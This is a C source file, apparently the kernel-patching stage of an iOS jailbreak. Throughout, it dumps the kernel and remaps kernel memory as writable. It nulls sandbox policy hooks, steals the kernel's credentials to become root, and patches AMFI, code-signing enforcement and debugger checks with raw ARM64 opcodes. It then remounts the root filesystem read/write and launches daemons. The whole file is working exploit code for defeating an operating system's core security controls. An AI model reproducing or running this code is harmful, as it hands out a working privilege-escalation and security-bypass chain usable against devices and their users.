#include "jailbreak.h"

#include <errno.h>
#include <stdio.h>
#include <string.h>

#include "bootstrap.h"
#include "common.h"

struct pfind_addresses pfaddrs = {0};

struct kstruct_offsets offsets = {
    .task_itk_space = 0x288,
    .ipc_port_ip_kobject = 0x68,
    .proc_pid = 0x10,
    .proc_p_ucred = 0xE8,
    .ipc_space_is_table = 0x20,
};

struct trigon_addresses ta = {0};

static void load_daemons(void) {
    pid_t pid = 0;
    posix_spawn(&pid, "/bin/bash", NULL, NULL, (char**)&(const char*[]){"/bin/bash", "/wtfis/loadruncmd", NULL}, environ);
    waitpid(pid, 0, 0);
    posix_spawn(&pid, "/bin/launchctl", NULL, NULL, (char**)&(const char*[]){"/bin/launchctl", "load", "/Library/LaunchDaemons", NULL}, environ);
    waitpid(pid, 0, 0);
    posix_spawn(&pid, "/bin/launchctl", NULL, NULL, (char**)&(const char*[]){"/bin/launchctl", "load", "/Library/NanoLaunchDaemons", NULL}, environ);
    waitpid(pid, 0, 0);
    posix_spawn(&pid, "/usr/libexec/CrashHouseKeeping_o", NULL, NULL, (char**)&(const char*[]){"/usr/libexec/CrashHouseKeeping_o", NULL}, environ);
    waitpid(pid, 0, 0);
}

static int dump_kernel(uint8_t* full_kern, uint32_t size, uint64_t base) {
    if ((size & 0xFFF) != 0) {
        return -1;
    }

    LOG("dumping kernel...");
    kread(base, full_kern, size);
    // FILE* file = fopen("/var/mobile/Media/kernel_dump.bin", "wb");
    // fwrite(full_kern, 1, size, file);
    // fclose(file);
    LOG("kernel dump complete");
    return 0;
}

static void patch_sbops(void) {
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_file_check_mmap), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_rename), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_rename), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_access), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_chroot), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_create), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_deleteextattr), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_exchangedata), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_exec), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_getattrlist), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_getextattr), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_ioctl), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_link), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_listextattr), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_open), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_readlink), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_setattrlist), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_setextattr), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_setflags), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_setmode), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_setowner), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_setutimes), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_setutimes), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_stat), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_truncate), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_unlink), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_notify_create), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_fsgetpath), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_vnode_check_getattr), 0);
    wk64(pfaddrs.sbops + offsetof(struct mac_policy_ops, mpo_mount_check_stat), 0);
}

static void remount_rootfs(void) {
    vm_offset_t off = 0xd8;

    uint64_t _rootvnode = pfaddrs.rootvnode;
    uint64_t rootfs_vnode = rk64(_rootvnode);
    uint64_t v_mount = rk64(rootfs_vnode + off);
    uint32_t v_flag = rk32(v_mount + 0x79);

    wk32(v_mount + 0x79, v_flag & ~(1 << 6));

    char* nm = strdup("/dev/disk0s1s1");
    int mntr = mount("hfs", "/", MNT_UPDATE, &nm);
    // if (mntr != 0) {
    //     ERR("Failed to remount / as read/write: %s", strerror(errno));
    //     return -1;
    // }
    LOG("Remounted / as read/write");

    v_mount = rk64(rootfs_vnode + off);
    wk32(v_mount + 0x79, v_flag);
}

static uint64_t get_kcred(void) {
    uint64_t original_cred = rk64(ta.selfproc + offsets.proc_p_ucred);
    uint64_t kern_cred = rk64(ta.kernproc + offsets.proc_p_ucred);
    wk64(ta.selfproc + offsets.proc_p_ucred, kern_cred);
    setuid(0);
    uid_t myuid = getuid();
    LOG("Who am I: %d", myuid);
    // if (myuid != 0) {
    //     return -1;
    // }
    return original_cred;
}

static void amfi_execve_hook_patch(void) {
    wk32(pfaddrs.cred_label_update_execve, 0xD503201F);         // NOP
    wk32(pfaddrs.cred_label_update_execve + 0x4, 0xB9400268);   // LDR W8, [X19]
    wk32(pfaddrs.cred_label_update_execve + 0x8, 0x32000D08);   // ORR W8, W8, #0xF
    wk32(pfaddrs.cred_label_update_execve + 0xC, 0x32060108);   // ORR W8, W8, #0x4000000
    wk32(pfaddrs.cred_label_update_execve + 0x10, 0x32040108);  // ORR W8, W8, #0x10000000
    wk32(pfaddrs.cred_label_update_execve + 0x14, 0x12136908);  // BIC W8, W8, #0xFF00
    wk32(pfaddrs.cred_label_update_execve + 0x18, 0xB9000268);  // STR W8, [X19]
    wk32(pfaddrs.cred_label_update_execve + 0x1C, 0xD2800000);  // MOV X0, #0
    wk32(pfaddrs.cred_label_update_execve + 0x20, 0xD10083BF);  // SUB SP, x29, #0x20
    wk32(pfaddrs.cred_label_update_execve + 0x24, 0xA9427BFD);  // LDP x29, x30, [SP, #0x20]
    wk32(pfaddrs.cred_label_update_execve + 0x28, 0xA9414FF4);  // LDP x20, x19, [SP, #0x10]
    wk32(pfaddrs.cred_label_update_execve + 0x2C, 0xA8C357F6);  // LDP x22, x21, [SP], #0x30
    wk32(pfaddrs.cred_label_update_execve + 0x30, 0xD65F03C0);  // RET
}

static void invalidate_tlb(void) {
    kcall(pfaddrs.invalidate_tlb, 1, 0, 0, 0, 0, 0, 0);
}

static void flush_cache(void) {
    kcall(pfaddrs.flushcache, 1, 0, 0, 0, 0, 0, 0);
}
void print_addresses(uint64_t slide) {
    LOG("INVALIDATE_TLB = %#llx (%#llx)", pfaddrs.invalidate_tlb, pfaddrs.invalidate_tlb - slide);
    LOG("FLUSHCACHE = %#llx (%#llx)", pfaddrs.flushcache, pfaddrs.flushcache - slide);
    LOG("ADD_X0_X0_0X40 = %#llx (%#llx)", pfaddrs.add_x0_x0_0x40, pfaddrs.add_x0_x0_0x40 - slide);
    LOG("CS_ENFORCEMENT_DISABLE = %#llx (%#llx)", pfaddrs.cs_enforcement_disable, pfaddrs.cs_enforcement_disable - slide);
    LOG("AMFI_GET_OUT_OF_MY_WAY = %#llx (%#llx)", pfaddrs.amfi_goomw, pfaddrs.amfi_goomw - slide);
    LOG("MOUNT_COMMON = %#llx (%#llx)", pfaddrs.mount_common, pfaddrs.mount_common - slide);
    LOG("VM_FAULT_ENTER = %#llx (%#llx)", pfaddrs.vm_fault_enter, pfaddrs.vm_fault_enter - slide);
    LOG("CRED_LABEL_UPDATE_EXECVE = %#llx (%#llx)", pfaddrs.cred_label_update_execve, pfaddrs.cred_label_update_execve - slide);
    LOG("TFP0 = %#llx (%#llx)", pfaddrs.tfp0, pfaddrs.tfp0 - slide);
    LOG("ICHDB_1 = %#llx (%#llx)", pfaddrs.ichdb_1, pfaddrs.ichdb_1 - slide);
    LOG("ICHDB_2 = %#llx (%#llx)", pfaddrs.ichdb_2, pfaddrs.ichdb_2 - slide);
    LOG("MAPIO = %#llx (%#llx)", pfaddrs.mapio, pfaddrs.mapio - slide);
    // LOG("SB_TRACE = %#llx (%#llx)", pfaddrs.sb_trace, pfaddrs.sb_trace - slide);
    // LOG("KERNEL_PMAP = %#llx (%#llx)", pfaddrs.kernel_pmap, pfaddrs.kernel_pmap - slide);
    // LOG("PHYS_ADDR = %#llx (%#llx)", pfaddrs.phys_addr, pfaddrs.phys_addr - slide);
    // LOG("GET_R00T = %#llx (%#llx)", pfaddrs.root_patch, pfaddrs.root_patch - slide);
    LOG("SBOPS = %#llx (%#llx)", pfaddrs.sbops, pfaddrs.sbops - slide);
}

static int make_kernel_rwx(uint64_t start, uint64_t end, uint64_t ttep) {
    uint64_t l2_table_pa = vtophys_lvl(ttep, start, 2);
    if (!l2_table_pa) {
        ERR("Failed to get L2 table PA");
        return -1;
    }
    uint64_t start_l2_idx = L2_INDEX(start);
    uint64_t end_l2_idx = L2_INDEX(end - 1);

    for (uint64_t l2_idx = start_l2_idx; l2_idx <= end_l2_idx; l2_idx++) {
        uint64_t l2_tte_va = phystokv_static(l2_table_pa) + l2_idx * sizeof(uint64_t);
        uint64_t tte = rk64(l2_tte_va);
        if (TTE_IS_BLOCK(tte)) {
            LOG("L2 BLOCK TTE: %#llx", tte);
            MAKE_WRITEABLE(tte);
            wk64(l2_tte_va, tte);
            continue;
        }
        if (!TTE_IS_TABLE(tte)) {
            ERR("Invalid L2 TTE at index %llu: %#llx", l2_idx, tte);
            return -1;
        }

        uint64_t l3_table_va = phystokv_static(TTE_GET_TABLE_PA(tte));
        LOG("L3 TABLE VA: %#llx", l3_table_va);
        uint64_t l3_table[512];
        kread(l3_table_va, l3_table, sizeof(l3_table));

        for (size_t l3_idx = 0; l3_idx < 512; l3_idx++) {
            MAKE_WRITEABLE(l3_table[l3_idx]);
        }
        kwrite(l3_table_va, l3_table, sizeof(l3_table));
    }
    return 0;
}

int jailbreak(void) {
    uint64_t slide = ta.slide;
    uint64_t kSize = ta.kVirtEnd - ta.kVirtbase;
    LOG("Kernel Base %#llx, Slide %#llx, kSize %#llx", ta.kVirtbase, slide, kSize);
    uint8_t* full_kern = (uint8_t*)malloc(kSize);
    dump_kernel(full_kern, kSize, ta.kVirtbase);

    pfaddrs.invalidate_tlb = KERNEL_BASE_ADDRESS + slide + find_invalidate_tlb(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.flushcache = KERNEL_BASE_ADDRESS + slide + find_flushcache(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.add_x0_x0_0x40 = KERNEL_BASE_ADDRESS + slide + find_add_x0_x0_0x40(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.cs_enforcement_disable = KERNEL_BASE_ADDRESS + slide + find_cs_enforcement_disable(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.amfi_goomw = pfaddrs.cs_enforcement_disable - 1;
    pfaddrs.mount_common = KERNEL_BASE_ADDRESS + slide + find_mount_common(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.vm_fault_enter = KERNEL_BASE_ADDRESS + slide + find_vm_fault_enter(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.cred_label_update_execve = KERNEL_BASE_ADDRESS + slide + find_cred_label_update_execve(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.tfp0 = KERNEL_BASE_ADDRESS + slide + find_tfp0(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.ichdb_1 = KERNEL_BASE_ADDRESS + slide + find_ICHDB_1(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.ichdb_2 = KERNEL_BASE_ADDRESS + slide + find_ICHDB_2(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.mapio = KERNEL_BASE_ADDRESS + slide + find_mapIO(KERNEL_BASE_ADDRESS, full_kern, kSize);
    // pfaddrs.sb_trace = KERNEL_BASE_ADDRESS + slide + find_sbtrace(KERNEL_BASE_ADDRESS, full_kern, kSize);
    // do proc -> task -> map -> pmap instead
    // pfaddrs.kernel_pmap = KERNEL_BASE_ADDRESS + slide + find_pmap_location(KERNEL_BASE_ADDRESS, full_kern, kSize);
    // pfaddrs.phys_addr = KERNEL_BASE_ADDRESS + slide + find_phys_addr(KERNEL_BASE_ADDRESS, full_kern, kSize);
    // pfaddrs.root_patch = KERNEL_BASE_ADDRESS + slide + find_get_root(KERNEL_BASE_ADDRESS, full_kern, kSize);
    pfaddrs.sbops = KERNEL_BASE_ADDRESS + slide + find_sandbox_mac_policy_ops(KERNEL_BASE_ADDRESS + slide, full_kern, kSize);
    pfaddrs.rootvnode = KERNEL_BASE_ADDRESS + slide + find_rootvnode(KERNEL_BASE_ADDRESS, full_kern, kSize);

    print_addresses(slide);
    init_kcall(ta.self_task);
    make_kernel_rwx(ta.kVirtbase, ta.kVirtEnd, ta.cpu_ttep);
    invalidate_tlb();
    flush_cache();

    LOG("Patching SBOPS...");
    patch_sbops();
    // LOG("Patching kernel...");
    LOG("Patching TFP0...");
    wk32(pfaddrs.tfp0, 0xD503201F);
    // flush_cache();
    LOG("Patching VM FAULT...");
    wk32(pfaddrs.vm_fault_enter, 0x5280002d);  // mov x13, #0x1
    //    LOG("Patching VM MAP...");
    //    LOG("Patching VM PROTECT...");
    LOG("Patching AMFI EXECVE HOOK...");
    amfi_execve_hook_patch();
    LOG("Patching ICANHASDEBUGGER1...");
    wk32(pfaddrs.ichdb_1, 0xD503201F);  // nop
    LOG("Patching ICANHASDEBUGGER2...");
    wk32(pfaddrs.ichdb_2, 0x52800020);  // mov x0, #0x1
    // LOG("Patching SBTRACE...");
    // wk32(pfaddrs.sb_trace, 0xD503201F); // nop
    LOG("Patching MAPIO...");
    wk32(pfaddrs.mapio, 0xD503201F);  // nop
    LOG("Patching CSENFORCEMENT DISABLE...");
    wk32(pfaddrs.cs_enforcement_disable, 1);
    LOG("Patching AMFI_GOOMW...");
    wk32(pfaddrs.amfi_goomw, 1);
    uint64_t original_cred = get_kcred();
    remount_rootfs();
    flush_cache();
    LOG("... done");
#ifndef UNTETHER
    int cb = check_bootstrap();
    if (cb < 0) {
        ERR("Failed to bootstrap.");
        wk64(ta.selfproc + offsets.proc_p_ucred, original_cred);
        return -1;
    }
#endif
    load_daemons();
    LOG("Restoring ucred...");
    wk64(ta.selfproc + offsets.proc_p_ucred, original_cred);
    return 0;
}
